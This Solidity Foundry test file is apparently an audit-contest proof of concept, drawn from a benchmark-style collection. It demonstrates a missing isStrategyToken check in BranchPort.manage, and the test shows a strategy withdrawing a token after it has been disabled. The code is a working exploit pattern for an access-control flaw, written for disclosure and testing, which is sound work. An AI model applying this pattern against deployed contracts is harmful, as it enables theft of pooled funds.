// SPDX-License-Identifier: MIT
// sample_id: ac_code4rena/2023-05-maia__H1
// Bug: BranchPort.manage checks isPortStrategy[msg.sender][_token] but does not check isStrategyToken[_token].
// Test shows: after a strategy token is disabled via toggleStrategyToken, the strategy can still call manage() to withdraw it.
pragma solidity ^0.8.18;

import "forge-std/Test.sol";
import "../../contracts/code4rena/2023-05-maia/H1_BranchPort/BranchPort.sol";

contract MockToken {
    mapping(address => uint256) public balanceOf;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        require(balanceOf[msg.sender] >= amount, "balance");
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

contract BranchPort_poc is Test {
    BranchPort public port;
    MockToken public token;

    address public owner = address(0xA1);
    address public coreRouter = address(0xA2);
    address public bridgeAgentFactory = address(0xA3);
    address public strategy = address(0xB1);

    function setUp() public {
        vm.warp(1 days + 1);
        port = new BranchPort(owner);
        vm.prank(owner);
        port.initialize(coreRouter, bridgeAgentFactory);

        token = new MockToken();
        token.mint(address(port), 1000e18);

        vm.startPrank(coreRouter);
        port.addStrategyToken(address(token), 5000); // 50% min reserve
        port.addPortStrategy(strategy, address(token), 500e18);
        vm.stopPrank();
    }

    function test_manage_disabledStrategyTokenStillWithdrawable() public {
        // Disable the strategy token
        vm.prank(coreRouter);
        port.toggleStrategyToken(address(token));
        assertFalse(port.isStrategyToken(address(token)));

        // Strategy can still call manage() and withdraw the disabled token
        uint256 balBefore = token.balanceOf(strategy);
        vm.prank(strategy);
        port.manage(address(token), 100e18);

        assertEq(token.balanceOf(strategy), balBefore + 100e18);
        assertEq(port.getStrategyTokenDebt(address(token)), 100e18);
    }
}
